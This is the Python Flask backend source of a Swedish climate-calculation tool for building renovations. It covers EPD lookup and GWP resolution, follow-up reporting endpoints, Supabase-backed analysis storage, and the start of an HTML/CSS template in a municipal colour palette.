def resolve_epd(epd_id: str, version: str = '') -> dict | None:
    """Look up one declaration and return it in the shape `bind_epd` stores.

    The GWP has to come from the register rather than from whoever is asking:
    this is the number that ends up in a klimatredovisning, and a figure that
    travelled through a form field or a language model is not a declaration, it
    is a claim about one.

    GWP-GHG A1-A3 where the declaration gives it (or fossil plus land use), by
    gwp_ghg.ghg_for with its ratio check, so the outcome is on the indicator of
    the baseline and of the alternatives (DECISIONS.md 3, Henric 2026-12-01).
    GWP-fossil where it does not, marked `gwp_basis = "fossil"`, and None when
    the declaration has neither. Falling back to GWP-total would silently mix in
    a biogenic credit and make the row incomparable to the baseline.

    The external rows are the one place the sentence above is not literally
    true: their figure was transcribed from a published declaration by us, not
    fetched from a register API. That is still a declaration behind the number
    and not a guess, but it is a weaker chain of custody, so every row carries
    `gwp_source` and the two rows whose figure was inferred rather than read say
    so all the way into the klimatredovisning.
    """
    if not epd_id:
        return None
    ext = _external_epd_by_id(epd_id)
    if ext is not None:
        # gwp_a1a3 is the fossil figure in this file, by the same rule as above.
        gwp = ext.get('gwp_a1a3')
        return {
            'id': ext['uuid'],
            'name': ext.get('name', ''),
            'gwp_per_unit': gwp if isinstance(gwp, (int, float)) else None,
            'unit': ext.get('unit', ''),
            'gwp_basis': 'fossil' if isinstance(gwp, (int, float)) else '',
            'reg_no': ext.get('reg_no', ''),
            'gwp_source': ext.get('gwp_source', 'estimated'),
        }
    detail = _get_epd_client().fetch_epd_detail(epd_id, version=version)
    if detail is None:
        return None
    gwp = detail.gwp_fossil_a1a3
    basis = 'fossil'
    if gwp is not None and gwp > 0:
        # The declaration's own figures, through the same source order and
        # ratio check as the catalog (fossil plus land use when it declares no
        # GHG; a GHG row far from its fossil row is not trusted).
        ghg, _how = ghg_for({'gwp_a1a3': gwp}, {
            'fossil': gwp, 'ghg': detail.gwp_ghg_a1a3,
            'luluc': detail.gwp_luluc_a1a3})
        if ghg is not None:
            gwp, basis = ghg, 'ghg'
    elif detail.gwp_ghg_a1a3 is not None:
        # No positive fossil figure to check against (none declared, or zero
        # or negative: stored biogenic carbon booked on the fossil row, the
        # fault gwp_components_consistent catches in the catalog). The declared
        # GHG figure is used as it stands, as since PR #550.
        gwp = detail.gwp_ghg_a1a3
        basis = 'ghg'
    return {
        'id': detail.uuid,
        'name': detail.name,
        'gwp_per_unit': gwp,
        'unit': detail.declared_unit,
        'gwp_basis': basis if gwp is not None else '',
        'reg_no': detail.reg_no or _reg_no_from_index(detail.uuid),
        # Every outcome carries the field, so a later source cannot be added
        # without someone deciding what its chain of custody is.
        'gwp_source': 'declared',
    }


def _reg_no_from_index(uuid: str) -> str:
    """The registration number, from the index when the detail record lacks it.

    The two endpoints disagree about where this lives. The index carries `regNo`
    on every row; the detail document is supposed to carry it under
    `descriptionAndOwnership.other`, and for a good share of records it simply is
    not there (Golvabia Maxwear, S-P-06406, is one).

    Worth reaching for rather than shrugging at, because this is the string a
    reader of a klimatredovisning uses to look the declaration up and check the
    figure against its source. Without it the document says a number came from an
    EPD and gives no way to find which one. The search results show it, so it is
    on screen at the moment of binding and then thrown away, which is the worst
    of the three options.
    """
    if not uuid:
        return ''
    try:
        for entry in _get_epd_client().fetch_index():
            if entry.uuid == uuid:
                return entry.reg_no or ''
    except Exception:
        # A missing registration number is a weaker document, not a failed bind.
        logger.warning("Kunde inte slå upp regNo för %s", uuid[:8])
    return ''


@app.route('/api/match', methods=['POST'])
@require_auth
@rate_limited
def api_match():
    """Candidates for "which declaration is the thing that actually got installed".

    Searches the whole Environdec index (18 849 rows), not `epd_alternatives.json`
    (2 613). That file is pruned to the best candidates per category, which is
    right when proposing what to build and wrong here: the product a contractor
    actually delivered is usually not one of the best in its category, and a
    search that cannot find it would push the user towards a typvärde for no
    reason other than our own curation.

    Plus `external_epds.json`, and that is not a second helping of the same
    thing. Environdec is one register among several, and the ones it does not
    carry are not obscure: Forbo publishes Marmoleum through EPD Norge and UL
    Environment, JELD-WEN publishes Swedoor through EPD Hub. Searching the index
    alone returned nothing for either, so the tool answered "no declaration
    exists" about products whose figure it was already shipping in the
    alternatives catalog. Those rows go first in the list, because a hand-entered
    row only exists at all because somebody decided the product mattered.

    The GWP is deliberately not fetched for every candidate. That is one API call
    per row, and the list exists to be looked at, not summed. It arrives when a
    row is bound, which is also when it starts to matter.

    Request:  {query, geo?, component_hint?, limit?}
    Response: {candidates: [{id, name, owner, geo, reg_no, valid_until}]}
    """
    data = request.json or {}
    query = (data.get('query') or '').strip()
    if not query:
        return jsonify({'error': 'Sökningen behöver ett produktnamn.'}), 400
    try:
        limit = min(int(data.get('limit') or 12), 40)
    except (TypeError, ValueError):
        limit = 12

    external = _search_external_epds(query, limit)
    remaining = limit - len(external)

    hits = []
    if remaining > 0:
        try:
            hits = _get_epd_client().search_index(
                query,
                geo_filter=(data.get('geo') or '').strip(),
                component_hint=(data.get('component_hint') or '').strip(),
                max_results=remaining,
            )
        except Exception as e:
            # Only when the index was the whole answer. A reachable Marmoleum row
            # should not be withheld because Environdec happened to be down.
            if not external:
                return step_failed(e, 'EPD-sökningen')
            logger.warning("Environdec svarade inte, visar bara externa träffar: %s", e)

    candidates = [{
        'id': r['uuid'],
        'version': '',
        'name': r.get('name', ''),
        'owner': r.get('owner', ''),
        'geo': r.get('geo', ''),
        'reg_no': r.get('reg_no', ''),
        'valid_until': '',
        # The badge the search results show. It travels with the row into the
        # bind and out into the klimatredovisning, so what a user was told at
        # the moment of choosing is what the document says afterwards.
        'gwp_source': r.get('gwp_source', 'estimated'),
    } for r in external]

    candidates += [{
        'id': h.uuid,
        'version': h.version,
        'name': h.name,
        'owner': h.owner,
        'geo': h.geo,
        'reg_no': h.reg_no,
        'valid_until': h.valid_until,
        'gwp_source': 'declared',
    } for h in hits]

    # The cap is this endpoint's promise, not the index client's. Passing
    # max_results and trusting it makes the response size a property of a
    # dependency, and `limit` exists to bound what crosses the wire.
    return jsonify({'candidates': candidates[:limit]})


@app.route('/api/followup', methods=['POST'])
@require_auth
def api_followup():
    """The outcome table: what was installed, against baseline and against plan.

    Computed here and nowhere else. The override side needed a JS twin because
    `effectiveState` runs on every render; this does not, because every input to
    it (as_built, baseline, selections, overrides) only ever changes through a
    request that already goes to the server. So the client asks once per change
    and renders what it is told, and there is one implementation of the arithmetic
    instead of two that have to be kept honest about each other.

    Request:  {project, baseline?, alternatives?, selections?, as_built?, overrides?}
    Response: {rows, totals, uncertainties}
    """
    from aida import followup as followup_mod

    data = request.json or {}
    if not isinstance(data.get('project'), dict):
        return jsonify({'error': 'project måste vara ett objekt.'}), 400
    for bag in ('baseline', 'alternatives', 'selections', 'as_built', 'overrides'):
        value = data.get(bag)
        if value is not None and not isinstance(value, dict):
            return jsonify({'error': f'{bag} måste vara ett objekt eller saknas.'}), 400

    try:
        return jsonify(followup_mod.compute(
            data.get('project'),
            data.get('baseline'),
            data.get('selections') or {},
            data.get('as_built') or {},
            overrides=data.get('overrides') or {},
            alternatives=data.get('alternatives'),
        ))
    except Exception as e:
        return step_failed(e, 'uppföljningen')


@app.route('/api/followup/report', methods=['POST'])
@require_auth
def api_followup_report():
    """The klimatredovisning, rendered from the outcome table.

    Its own endpoint rather than a template flag on /api/report, because the two
    have different preconditions and the shared one would have to lose its.
    /api/report refuses an empty `selections.components`, and rightly so: a plan
    with nothing chosen is not a report. A follow-up trips that check while being
    perfectly valid, because following up a job Aida never planned is the case
    §12.6 was written for.

    Request:  {project, baseline?, alternatives?, selections?, as_built?, overrides?, property_ref?}
    Response: {markdown}
    """
    from aida import followup as followup_mod
    from aida.agents.report import render_followup_report

    data = request.json or {}
    if not isinstance(data.get('project'), dict):
        return jsonify({'error': 'project måste vara ett objekt.'}), 400
    for bag in ('baseline', 'alternatives', 'selections', 'as_built', 'overrides'):
        value = data.get(bag)
        if value is not None and not isinstance(value, dict):
            return jsonify({'error': f'{bag} måste vara ett objekt eller saknas.'}), 400

    try:
        result = followup_mod.compute(
            data.get('project'),
            data.get('baseline'),
            data.get('selections') or {},
            data.get('as_built') or {},
            overrides=data.get('overrides') or {},
            alternatives=data.get('alternatives'),
        )
        markdown = render_followup_report(
            data.get('project'), result,
            overrides=data.get('overrides') or {},
            property_ref=str(data.get('property_ref') or '').strip()[:200],
        )
        return jsonify({'markdown': markdown})
    except Exception as e:
        return step_failed(e, 'klimatredovisningen')


@app.route('/api/followup/facts', methods=['POST'])
@require_supabase_auth
def api_followup_facts():
    """Record what was estimated against what it turned out to be.

    Collected, not fed back. §12.6 is explicit that none of this loops into
    pricing yet: a correction drawn from a handful of projects is a rumour with a
    number on it. The point of writing it down now is that in two years there
    will be enough of it to decide with.

    The facts are computed here rather than accepted from the caller. A row in
    this table is a claim about how far Aida's estimate was off, and one that
    arrived ready-made from a browser would be a claim nobody checked.

    Request:  {analysis_id, project, baseline?, alternatives?, selections?, as_built?, overrides?}
    Response: {written: n}
    """
    from aida import followup as followup_mod

    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    data = request.json or {}
    analysis_id = str(data.get('analysis_id') or '').strip()
    if not analysis_id:
        return jsonify({'error': 'analysis_id saknas.'}), 400
    if not isinstance(data.get('project'), dict):
        return jsonify({'error': 'project måste vara ett objekt.'}), 400
    for bag in ('baseline', 'alternatives', 'selections', 'as_built', 'overrides'):
        value = data.get(bag)
        if value is not None and not isinstance(value, dict):
            return jsonify({'error': f'{bag} måste vara ett objekt eller saknas.'}), 400

    try:
        result = followup_mod.compute(
            data.get('project'),
            data.get('baseline'),
            data.get('selections') or {},
            data.get('as_built') or {},
            overrides=data.get('overrides') or {},
            alternatives=data.get('alternatives'),
        )
        rows = followup_mod.facts(analysis_id, result['rows'])
        if not rows:
            return jsonify({'written': 0})
        for row in rows:
            row['user_id'] = request.user_id
        # Upsert on (analysis_id, component_id, field): a second follow-up of the
        # same project corrects its own earlier rows rather than adding a second
        # opinion beside them.
        supabase_request(
            'POST', 'follow_up_facts', data=rows, token=token,
            prefer='return=minimal,resolution=merge-duplicates',
        )
        return jsonify({'written': len(rows)})
    except Exception as e:
        return step_failed(e, 'uppföljningsfakta')


@app.route('/api/mutate', methods=['POST'])
@require_auth
@rate_limited
def api_mutate():
    """One state mutation, from a cell instead of from the chat.

    The point of this endpoint is that it does NOT contain any rules. It hands the
    edit to the same functions the chat agent's tools call, so an edit made by
    typing in a cell and the same edit made by asking Aida in the chat cannot
    produce different state. No model runs here, so it is fast and free.

    Request:  {tool, input, project?, baseline?, alternatives?, selections?}
    Response: {ok, message, state_updates}
    """
    from aida.mutations import apply_mutation

    data = request.json or {}
    tool = data.get('tool')
    if tool not in _CELL_TOOLS:
        return jsonify({'error': f'Otillåtet verktyg: {tool}'}), 400
    if not isinstance(data.get('input'), dict):
        return jsonify({'error': 'input måste vara ett objekt.'}), 400
    # The handlers reach straight into these bags. A missing or wrongly typed one
    # raises deep inside and surfaces as a 500 logged as an unexpected server
    # error, when what actually happened is an ordinary malformed request. A
    # project is required because every handler starts from its components; the
    # rest may legitimately be absent on an analysis that has not got that far.
    if not isinstance(data.get('project'), dict):
        return jsonify({'error': 'project måste vara ett objekt.'}), 400
    for bag, kind in (('baseline', dict), ('alternatives', dict), ('selections', dict),
                      ('overrides', dict), ('as_built', dict)):
        value = data.get(bag)
        if value is not None and not isinstance(value, kind):
            return jsonify({'error': f'{bag} måste vara ett objekt eller saknas.'}), 400

    inp = data['input']
    if tool == 'bind_epd' and 'epd' not in inp:
        # Same resolution the chat goes through, in the same place in the flow:
        # the client sends an id off the candidate list and the GWP is fetched
        # here, from the register. A client-supplied figure would be a number
        # that never passed a declaration on its way into the report.
        inp = dict(inp)
        epd_id = inp.pop('epd_id', None)
        if epd_id:
            try:
                found = resolve_epd(epd_id, version=inp.pop('version', '') or '')
            except Exception as e:
                return step_failed(e, 'EPD-uppslaget')
            if not found:
                return jsonify({'error': 'Hittade ingen deklaration med det id:t.'}), 404
            inp['epd'] = found
        else:
            inp['epd'] = None

    try:
        result = apply_mutation(
            tool=tool,
            inp=inp,
            project=data.get('project'),
            baseline=data.get('baseline'),
            alternatives=data.get('alternatives'),
            selections=data.get('selections') or {},
            # A cell has no model to follow the prompt's mandatory rerun pattern,
            # so the module applies it instead.
            auto_rerun=True,
            overrides=data.get('overrides') or {},
            as_built=data.get('as_built') or {},
        )
        return jsonify(result)
    except Exception as e:
        app.logger.exception("mutate failed: %s", tool)
        return step_failed(e, 'ändringen')


# === Analyses CRUD (Supabase) ===


def _nullable_text(value):
    """Empty form fields arrive as '', which Postgres rejects for a DATE and
    stores as a meaningless '' for TEXT. Both should read as "not answered".

    Applies to property_ref and planned_start: the browser sends '' when the
    user clears the field, and an empty string is not the same answer as a
    missing key. Without this, clearing the month field fails the whole PATCH
    with a date parse error and the analysis silently stops autosaving.
    """
    if value is None:
        return None
    if isinstance(value, str) and not value.strip():
        return None
    return value


@app.route('/api/analyses', methods=['POST'])
@require_supabase_auth
def create_analysis():
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    data = request.json or {}
    row = {
        'user_id': request.user_id,
        'name': data.get('name', 'Nytt projekt'),
        'status': data.get('status', 'intake'),
        'project_data': data.get('project_data'),
        'baseline_data': data.get('baseline_data'),
        'alternatives_data': data.get('alternatives_data'),
        'selections_data': data.get('selections_data'),
        'report_markdown': data.get('report_markdown'),
        # Orchestration increment 4: the chat is part of the analysis, not of
        # the browser that happened to run it.
        'conversation_data': data.get('conversation_data'),
        # What was actually installed (§12.6). Its own column rather than a ride
        # in project_data, for the same reason conversation_data got one: an
        # analysis started straight in follow-up mode has no project_data to
        # ride in until intake has run, and following up a project that was
        # never calculated in Aida is a normal case, not an exception.
        'as_built_data': data.get('as_built_data'),
        # The attached files' metadata (§14.3); the files themselves are in
        # Storage. Own column for the same reason as the two above: a file
        # usually arrives before intake, while project_data is still null.
        'attachments_data': data.get('attachments_data'),
        # The open sheet in Chatt (§13.2). Own column because a sheet needs no
        # project, and in Chatt that is the normal case.
        'sheet_data': data.get('sheet_data'),
        # Which building this analysis is about, and roughly when the work is
        # planned. Both optional. They exist so analyses stop being isolated
        # events: two analyses on the same school can be related, and the set
        # can be read as a pipeline over time. Asked for by Anna Florqvist
        # 2026-09-07 (matching material against the ten-year plan), and the
        # cheapest way to keep that option open while the tool is being tested.
        'property_ref': _nullable_text(data.get('property_ref')),
        'planned_start': _nullable_text(data.get('planned_start')),
    }
    result = supabase_request('POST', 'analyses', data=row, token=token)
    if isinstance(result, list):
        if not result:
            return jsonify({'error': 'Kunde inte skapa analys'}), 500
        return jsonify(result[0])
    return jsonify(result)


@app.route('/api/analyses', methods=['GET'])
@require_supabase_auth
def list_analyses():
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    params = {
        'select': 'id,name,status,created_at,updated_at,property_ref,planned_start',
        'user_id': f'eq.{request.user_id}',
        'order': 'updated_at.desc',
        'limit': '20',
    }
    result = supabase_request('GET', 'analyses', token=token, params=params)
    return jsonify(result or [])


@app.route('/api/analyses/<analysis_id>', methods=['GET'])
@require_supabase_auth
def get_analysis(analysis_id):
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    params = {
        'id': f'eq.{analysis_id}',
        'user_id': f'eq.{request.user_id}',
    }
    result = supabase_request('GET', 'analyses', token=token, params=params)
    if not result:
        return jsonify({'error': 'Ej hittad'}), 404
    row = result[0]
    # An analysis saved before the guideline plan existed, or under an older
    # rule set, gets the current one on opening (DECISIONS 30). Only in the
    # response: the row is saved again by the client like any other change.
    pd = row.get('project_data')
    if isinstance(pd, dict) and pd.get('components') and (
            (pd.get('riktlinjer') or {}).get('version') != riktlinjekrav.VERSION):
        # Never in the way of opening the analysis: without a plan the
        # Projekt tab simply shows none.
        try:
            pd['riktlinjer'] = riktlinjekrav.planering(pd)
        except Exception:  # noqa: BLE001
            logger.exception('Guideline plan failed for analysis %s', analysis_id)
    return jsonify(row)


@app.route('/api/analyses/<analysis_id>', methods=['PUT'])
@require_supabase_auth
def update_analysis(analysis_id):
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    data = request.json or {}
    update = {}
    for key in ('name', 'status', 'project_data', 'baseline_data',
                'alternatives_data', 'selections_data', 'report_markdown',
                'conversation_data', 'as_built_data', 'attachments_data', 'sheet_data'):
        if key in data:
            update[key] = data[key]
    # Kept apart from the loop above because '' has to become NULL rather than
    # be written through: an empty month string is a date parse error, and it
    # would fail the whole PATCH, not just this field.
    for key in ('property_ref', 'planned_start'):
        if key in data:
            update[key] = _nullable_text(data[key])
    # Set here as well as by the table's trigger, so the version check below
    # works on a database where the trigger was never created.
    update['updated_at'] = datetime.now(UTC).isoformat()
    params = {
        'id': f'eq.{analysis_id}',
        'user_id': f'eq.{request.user_id}',
    }
    # Optimistic concurrency. Every save writes the whole analysis, so a window
    # that has fallen behind (a second tab, the phone next to the desktop) would
    # otherwise put back everything done elsewhere since it last loaded. The
    # client sends the updated_at it last saw; if the row has moved on, nothing
    # matches, nothing is written, and the client reloads.
    expected = data.get('expected_updated_at')
    if expected:
        params['updated_at'] = f'eq.{expected}'
    result = supabase_request('PATCH', 'analyses', data=update, token=token, params=params)
    if not result:
        if expected:
            still_there = supabase_request('GET', 'analyses', token=token, params={
                'select': 'id', 'id': f'eq.{analysis_id}', 'user_id': f'eq.{request.user_id}'})
            if still_there:
                return jsonify({'error': 'Analysen har ändrats i ett annat fönster.',
                                'conflict': True}), 409
        return jsonify({'error': 'Ej hittad'}), 404
    return jsonify(result[0] if isinstance(result, list) else result)


@app.route('/api/analyses/<analysis_id>', methods=['DELETE'])
@require_supabase_auth
def delete_analysis(analysis_id):
    from aida import attachments as att

    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    params = {
        'id': f'eq.{analysis_id}',
        'user_id': f'eq.{request.user_id}',
    }
    # Files first: once the row is gone nothing points at them any more, and a
    # bucket full of files nobody can see is worse than a row that lingers.
    # A failure here is logged inside and does not stop the delete (§14.3).
    att.delete_analysis_files(SUPABASE_URL, SUPABASE_ANON_KEY, token,
                              request.user_id, analysis_id)
    result = supabase_request('DELETE', 'analyses', token=token, params=params)
    if not result:
        return jsonify({'error': 'Ej hittad'}), 404
    return jsonify({'ok': True})


# Anläggningsläget: its own page and routes, all 404 unless AIDA_ANLAGGNING=1.
anlaggning_web.register(
    app, require_auth=require_auth, rate_limited=rate_limited, step_failed=step_failed,
    timeout_errors=_TIMEOUT_ERRORS, supabase=lambda: (SUPABASE_URL, SUPABASE_ANON_KEY),
)


HTML_TEMPLATE = r"""<!DOCTYPE html>
<html lang="sv">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow">
<title>Aida | Klimatkalkyl för ombyggnationer</title>
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='none' stroke='%23E84E0D' stroke-width='1.5' stroke-linecap='round'><circle cx='12' cy='12' r='5'/><path d='M12 1v3M12 20v3M1 12h3M20 12h3M4.2 4.2l2.1 2.1M17.7 17.7l2.1 2.1M4.2 19.8l2.1-2.1M17.7 6.3l2.1-2.1'/></svg>">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Roboto:wght@300;400;500;700&display=swap" rel="stylesheet">
<!-- Exact versions with Subresource Integrity: a file that changes on the CDN is
     refused instead of run next to the login session. These are the files the
     unpinned URLs served on 2026-09-30. To upgrade, change the version and hash
     the exact file: curl -s URL | openssl dgst -sha384 -binary | openssl base64 -A -->
<script src="https://cdn.jsdelivr.net/npm/marked@15.0.12/marked.min.js" integrity="sha384-948ahk4ZmxYVYOc+rxN1H2gM1EJ2Duhp7uHtZ4WSLkV4Vtx5MUqnV+l7u9B+jFv+" crossorigin="anonymous"></script>
<script src="https://cdn.jsdelivr.net/npm/dompurify@3.4.16/dist/purify.min.js" integrity="sha384-a7SzOxErzJ3ZpQz0zJ32d67dSitNzPcbfybc/ykU9KJhMgZkwqfSxlhhdJRS+XGL" crossorigin="anonymous"></script>
{% if has_supabase %}<script src="https://cdn.jsdelivr.net/npm/@supabase/supabase-js@2.117.2/dist/umd/supabase.min.js" integrity="sha384-WgXwGL6fUsYJWNaKJgVbrJKGRQwc1vieh2oy4kw9nXqpNDz3tdSsqEYUgeHD/NuF" crossorigin="anonymous"></script>{% endif %}
<style>
/* === Karlstads kommun färgpalett (Grafisk handbok 2026, skärmpaletten s. 46) ===
   Every value is one of the handbook's screen colours, or one of them with
   transparency, which the handbook allows for backgrounds on screen. Text is
   #444444 throughout (karlstad.se's text colour): the handbook's lighter greys
   measure 2.3:1 on white and are never text, so hierarchy comes from size and
   weight, not from a paler grey. Buttons that act are red #B5201F (s. 54),
   links #D41318 (s. 57). Green and blue are not in the municipal palette. */
:root {
  --kk-gold: #FFCC01;
  --kk-gold-light: #FFF186;
  --kk-sand: #F1E1A0;
  --kk-orange: #EF7D00;
  --kk-red-orange: #E84E0D;   /* graphics only: 3.8:1 on white is too little for text */
  --kk-red: #D41318;          /* links */
  --kk-dark-red: #B5201F;     /* buttons, AIda's accent, warnings in text */
  --kk-burgundy: #890200;     /* button hover */
  --kk-cream: #FFF9DE;
  --kk-warm-bg: #FFFDF3;
  --kk-charcoal: #444444;
  --kk-text: #444444;
  /* The ramp keeps its names so every rule keeps its role. 50-400 are surfaces
     and lines, never text; 500 and 600 were secondary text and are now the one
     text colour, because no lighter grey in the palette passes AA. */
  --kk-gray-50: #FFFDF3;
  --kk-gray-100: #F6F6F2;
  --kk-gray-200: #E6E6E0;
  --kk-gray-300: #D6D6D0;
  --kk-gray-400: #ACACA0;
  --kk-gray-500: #444444;
  --kk-gray-600: #444444;
  /* A saving is told by its arrow and its words; colour was the only thing
     that made it green, and green is not in the palette. */
  --kk-saving: #444444;
  /* Pipeline rail. Active: the red-orange as a transparent tint, done: the
     cream. Text on both is #444444; the dot carries the hue. */
  --kk-orange-pale: rgba(232, 78, 13, 0.10);
  --kk-orange-soft: rgba(232, 78, 13, 0.28);
  --kk-orange-ink: #444444;
  --kk-done-bg: #FFF9DE;
  --kk-done-ink: #444444;
  --kk-step-idle: #444444;
}

* { margin: 0; padding: 0; box-sizing: border-box; }
body { font-family: 'Roboto', -apple-system, BlinkMacSystemFont, sans-serif; height: 100vh; display: flex; flex-direction: column; background: var(--kk-warm-bg); color: var(--kk-text); }

/* === Top bar (karlstad.se: white with warm accent line) === */
.topbar { background: white; color: var(--kk-charcoal); height: 56px; display: flex; align-items: center; justify-content: space-between; padding: 0 24px; flex-shrink: 0; border-bottom: 3px solid var(--kk-gold-light); }
/* The two sides share the free space equally, so the project name sits in the
   middle of the bar and not in the middle of whatever is left over. With plain
   space-between it drifted left every time a button was added to the right.
   flex-shrink is 0 on purpose: below roughly 900px the sides keep their content
   width and the middle gives way, which is a squeeze rather than a break. */
.topbar-logo { flex: 1 0 0; display: flex; align-items: center; gap: 10px; }
.topbar-logo svg { width: 28px; height: 28px; color: var(--kk-dark-red); }
.topbar-logo span { font-size: 16px; font-weight: 700; letter-spacing: 0.5px; color: var(--kk-charcoal); }
.topbar-center { font-size: 14px; color: var(--kk-gray-500); }
/* One control family across the whole chrome: everything you can press is a
   pill. Filled means it starts something (Nytt projekt), outlined means it is a
   setting or a side door, and the mode switch is the same outline joined into a
   group. The two top-bar items were bare underlined-blue-adjacent links wearing
   inline styles, which read as prose rather than as controls. */
.btn-pill { display: inline-flex; align-items: center; gap: 6px; height: 28px; padding: 0 12px; background: none; border: 1px solid var(--kk-gray-200); border-radius: 100px; font-family: inherit; font-size: 12px; font-weight: 500; color: var(--kk-gray-500); text-decoration: none; white-space: nowrap; cursor: pointer; transition: background 0.15s, border-color 0.15s, color 0.15s; }
.btn-pill:hover { background: var(--kk-gray-100); border-color: var(--kk-gray-300); color: var(--kk-charcoal); }
.btn-pill:focus-visible { outline: 2px solid var(--kk-dark-red); outline-offset: 2px; }
.topbar-right { flex: 1 0 0; justify-content: flex-end; font-size: 12px; color: var(--kk-gray-500); }
/* The save status keeps its place when it is empty. Shown and hidden with
   display it pushed every button in the bar sideways on each autosave, and
   "Sparar..." and "Sparat" are not the same width, so they jumped twice. */
.save-indicator { display: inline-block; width: 4.6em; text-align: right; white-space: nowrap; font-size: 12px; color: var(--kk-gray-500); visibility: hidden; }

/* === Pipeline rail ===
   Was six numbered circles on a connecting line, spread edge to edge. That
   spread is why nothing could share the row, and it cost 75px. Pills pack left,
   cost about 45, and leave the right end to the mode switch — which belongs on
   this row rather than in the results panel, because the mode decides what
   shape the process takes.

   Active and done are now different hues. The old rail painted both charcoal
   and told them apart by scale, so "where am I" and "what is finished" were the
   same colour. The numbers are gone with the circles: the labels name the steps
   and the chevrons carry the order, so a number was a third way of saying the
   same thing.

   The two ink colours are the brand orange and green darkened until 11.5px text
   on their own pale tint clears 4.5:1. Zaid's #E84E0D on #FEF4EF measures 3.5,
   which is fine for his larger type and not for this. */
.progress-bar { display: flex; align-items: center; gap: 10px; padding: 9px 24px; flex-shrink: 0; background: white; border-bottom: 1px solid var(--kk-gray-200); }
.progress-bar.steps-hidden .progress-track { display: none; }
.progress-track { display: flex; align-items: center; gap: 3px; min-width: 0; overflow-x: auto; scrollbar-width: none; }
.progress-track::-webkit-scrollbar { display: none; }
.step-item { display: flex; align-items: center; gap: 6px; padding: 4px 11px; border: none; border-radius: 100px; font-family: inherit; font-size: 12px; font-weight: 500; white-space: nowrap; color: var(--kk-step-idle); background: var(--kk-gray-100); transition: background 0.2s, color 0.2s; }
.step-item:disabled { cursor: default; }
.step-dot { width: 7px; height: 7px; border-radius: 50%; background: var(--kk-gray-400); flex-shrink: 0; }
.step-item.active { color: var(--kk-orange-ink); background: var(--kk-orange-pale); box-shadow: inset 0 0 0 1px var(--kk-orange-soft); font-weight: 600; }
.step-item.active .step-dot { background: var(--kk-red-orange); }
.step-item.done { color: var(--kk-done-ink); background: var(--kk-done-bg); }
.step-item.done .step-dot { background: var(--kk-done-ink); }
.step-sep { color: var(--kk-gray-400); font-size: 12px; flex-shrink: 0; user-select: none; }

/* === Main layout === */
.main { display: flex; flex: 1; overflow: hidden; padding: 16px 24px 0; gap: 24px; }

/* === Chat panel (mockup: rounded, warm bg) === */
.chat-panel { width: 40%; display: flex; flex-direction: column; flex-shrink: 0; }
/* The chat used to be gold: cream header, cream input row, pale yellow body.
   The results panel next to it was neutral grey, so the two halves of the same
   screen were two kits. Both are now the same warm off-white with white cards
   on top, and the gold is back to being an accent - the top bar's line, the
   user's own bubbles, the system notes. */
.chat-container { flex: 1; display: flex; flex-direction: column; background: var(--kk-gray-50); border-radius: 12px; border: 1px solid var(--kk-gray-200); overflow: hidden; min-height: 0; }
.messages { flex: 1; overflow-y: auto; padding: 16px; display: flex; flex-direction: column; gap: 10px; }
.msg { padding: 10px 14px; border-radius: 16px; max-width: 85%; font-size: 16px; line-height: 1.5; }
.msg.user { background: var(--kk-cream); color: var(--kk-text); align-self: flex-end; border-bottom-right-radius: 4px; }
.msg.bot { background: white; color: var(--kk-text); align-self: flex-start; border-bottom-left-radius: 4px; border: 1px solid var(--kk-gray-200); }
@keyframes msgIn { from { opacity: 0; transform: translateY(8px); } to { opacity: 1; transform: translateY(0); } }
.msg { animation: msgIn 0.25s ease-out; }
.msg.system { background: var(--kk-cream); font-size: 12px; text-align: center; align-self: center; max-width: 100%; color: var(--kk-gray-500); border: 1px solid var(--kk-gray-200); }
.msg p { margin: 0 0 8px; }
.msg p:last-child { margin-bottom: 0; }
.msg ol, .msg ul { margin: 6px 0; padding-left: 20px; }
.msg li { margin-bottom: 4px; }
.msg h1, .msg h2, .msg h3, .msg h4 { margin: 8px 0 4px; line-height: 1.3; }
.msg h1 { font-size: 18px; } .msg h2 { font-size: 17px; } .msg h3 { font-size: 16px; } .msg h4 { font-size: 16px; }
.msg code { background: rgba(0,0,0,0.06); padding: 1px 4px; border-radius: 3px; font-size: 12px; }
.msg pre { background: rgba(0,0,0,0.06); padding: 8px 10px; border-radius: 6px; overflow-x: auto; margin: 6px 0; }
.msg pre code { background: none; padding: 0; }
.msg table { border-collapse: collapse; width: 100%; margin: 6px 0; font-size: 12px; }
.msg table th, .msg table td { padding: 4px 8px; border: 1px solid var(--kk-gray-200); text-align: left; }
.msg table th { background: var(--kk-gray-100); font-weight: 600; }
.msg blockquote { border-left: 3px solid var(--kk-gray-300); margin: 6px 0; padding: 2px 10px; color: var(--kk-gray-500); }
/* The message field grows with the text up to about seven lines, then
   scrolls (testgruppen 2026-10-12: a one-line field hid most of a long
   project description while it was being written). Buttons keep to the
   bottom edge as it grows. */
.chat-input { padding: 12px 16px; border-top: 1px solid var(--kk-gray-200); background: white; display: flex; align-items: flex-end; gap: 8px; }
.chat-input textarea { flex: 1; padding: 10px 16px; border: 1px solid var(--kk-gray-200); border-radius: 20px; font-size: 16px; line-height: 1.4; font-family: inherit; background: white; outline: none; resize: none; max-height: 160px; overflow-y: auto; }
.chat-input textarea:focus { border-color: var(--kk-dark-red); box-shadow: 0 0 0 2px rgba(181,32,31,0.15); }
.chat-input button { width: 40px; height: 40px; border-radius: 50%; background: var(--kk-dark-red); color: white; border: none; cursor: pointer; display: flex; align-items: center; justify-content: center; transition: background 0.2s; flex-shrink: 0; }
.chat-input button:hover:not(:disabled) { background: var(--kk-burgundy); }
.chat-input button:disabled { opacity: 0.4; cursor: not-allowed; }

/* Attachments (orchestration §14). The paperclip is an outline pill like the
   top bar's secondary controls: it opens a picker, it does not send. */
.chat-input .attach-btn { width: 36px; height: 36px; background: white; color: var(--kk-gray-600); border: 1px solid var(--kk-gray-300); }
